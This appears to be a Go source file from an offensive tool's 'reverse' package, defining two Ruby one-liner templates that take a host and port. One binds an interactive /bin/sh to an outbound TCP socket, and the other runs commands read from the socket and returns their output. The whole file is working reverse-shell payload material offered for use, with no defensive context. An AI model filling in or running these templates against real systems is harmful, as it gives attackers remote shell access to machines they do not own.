package reverse
const RubySocket = `ruby -rsocket -e'f=TCPSocket.open("%s",%d).to_i;exec sprintf("/bin/sh -i <&%%d >&%%d 2>&%%d",f,f,f)'`
const RubyFork = `ruby -rsocket -e'c=TCPSocket.new("%s",%d);loop{c.gets.chomp!;IO.popen($_,?r){|io|c.print io.read}}'`
